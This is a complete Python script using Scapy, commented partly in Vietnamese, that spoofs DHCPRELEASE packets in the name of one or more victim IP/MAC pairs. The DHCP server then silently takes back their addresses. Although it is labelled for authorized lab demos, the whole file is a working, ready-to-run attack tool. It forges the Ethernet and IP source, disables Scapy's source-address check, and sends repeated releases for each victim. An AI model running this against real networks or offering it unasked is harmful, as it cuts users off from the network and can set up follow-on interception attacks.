#!/usr/bin/env python3
"""
DHCP RELEASE Spoofing - Silent version
For demo / educational use in authorized lab environments only.

Mechanism: Attacker gửi gói DHCPRELEASE giả mạo từ IP/MAC của victim đến DHCP server,
dẫn đến server thu hồi (release) IP thuê của victim. Victim không cần gõ lệnh gì -
toàn bộ diễn ra ngầm sau lưng, tương đương với victim chạy: dhclient -r eth0

Usage:
    sudo python3 dhcp_release_spoof.py
Then follow the prompts in the terminal.
"""

from scapy.all import *
import random
import time
import os
import sys


def check_root():
    if os.geteuid() != 0:
        print("[!] Cần chạy với quyền root/sudo (ví dụ: sudo python3 dhcp_release_spoof.py)")
        sys.exit(1)


def input_interface():
    available = get_if_list()
    print("Available interfaces:")
    for name in available:
        print(f"  - {name}")

    while True:
        iface = input("Enter interface to use (e.g. eth0): ").strip()
        if iface in available:
            return iface
        print(f"  -> Interface '{iface}' not found in the list above, please try again.")


def is_valid_ip(ip):
    parts = ip.strip().split(".")
    if len(parts) != 4:
        return False
    return all(p.isdigit() and 0 <= int(p) <= 255 for p in parts)


def is_valid_mac(mac):
    parts = mac.strip().split(":")
    if len(parts) != 6:
        return False
    try:
        return all(0 <= int(p, 16) <= 255 for p in parts)
    except ValueError:
        return False


def input_server_ip():
    while True:
        server_ip = input("Enter DHCP server IP (e.g. 192.168.0.100): ").strip()
        if is_valid_ip(server_ip):
            return server_ip
        print("  -> Invalid IP, please try again.")


def input_victims():
    """
    Allow input of multiple (victim_ip, victim_mac) pairs.
    Empty line to finish.
    """
    victims = []
    print("\nEnter victim list, one per line, in the format:")
    print("  <victim IP> <victim MAC>")
    print("  Example: 10.10.0.111 00:0c:29:04:af:03")
    print("Press Enter on an empty line to finish.\n")

    idx = 1
    while True:
        line = input(f"Victim #{idx} (Enter to stop): ").strip()
        if line == "":
            break

        parts = line.split()
        if len(parts) != 2:
            print("  -> Invalid format, need exactly 2 values separated by space. Please re-enter this line.")
            continue

        victim_ip, victim_mac = parts
        if not is_valid_ip(victim_ip):
            print(f"  -> IP '{victim_ip}' is invalid. Please re-enter this line.")
            continue
        if not is_valid_mac(victim_mac):
            print(f"  -> MAC '{victim_mac}' is invalid (expected xx:xx:xx:xx:xx:xx). Please re-enter this line.")
            continue

        victims.append((victim_ip, victim_mac))
        idx += 1

    return victims


def send_release(iface, server_ip, victim_ip, victim_mac, count=3, interval=0.5):
    """
    Gửi gói DHCPRELEASE giả mạo từ IP/MAC của victim đến DHCP server.
    Tương đương với việc victim chạy: dhclient -r eth0 (nhưng attacker làm thay victim).
    """
    # BẮT BUỘC: tắt kiểm tra IP nguồn của Scapy, cho phép gửi gói từ IP spoofed
    conf.checkIPaddr = False

    mac_bytes = bytes.fromhex(victim_mac.replace(":", ""))
    xid = random.randint(1, 0xFFFFFFFF)

    release = (
        Ether(dst="ff:ff:ff:ff:ff:ff", src=victim_mac) /
        IP(src=victim_ip, dst=server_ip) /
        UDP(sport=68, dport=67) /
        BOOTP(op=1, chaddr=mac_bytes, ciaddr=victim_ip, xid=xid) /
        DHCP(options=[
            ("message-type", "release"),
            ("server_id", server_ip),
            "end"
        ])
    )

    for i in range(count):
        sendp(release, iface=iface, verbose=0)
        if i < count - 1:
            time.sleep(interval)


def main():
    print("=" * 60)
    print(" DHCP RELEASE SPOOFING - Silent (victim không cần làm gì)")
    print("=" * 60)

    check_root()

    iface = input_interface()
    server_ip = input_server_ip()
    victims = input_victims()

    if not victims:
        print("\nNo victims provided. Exiting.")
        return

    count = 3
    interval = 0.5

    print(f"\n[*] Ready to send spoofed DHCPRELEASE packets on interface '{iface}'")
    print(f"[*] Target DHCP Server : {server_ip}")
    print(f"[*] Number of victims  : {len(victims)}")
    print(f"[*] Packets per victim : {count} (interval {interval}s)\n")

    for i, (victim_ip, victim_mac) in enumerate(victims, start=1):
        try:
            send_release(iface, server_ip, victim_ip, victim_mac, count=count, interval=interval)
            print(f"[+] #{i} Sent spoofed RELEASE for IP {victim_ip} (MAC {victim_mac})")
        except Exception as e:
            print(f"[-] #{i} Failed to send RELEASE for {victim_ip}: {e}")

    print("\n[*] Done. Check the Address Leases on the DHCP server to verify.")
    print("[*] Victim's IP should now be released (tương đương victim chạy: dhclient -r eth0)")


if __name__ == "__main__":
    main()
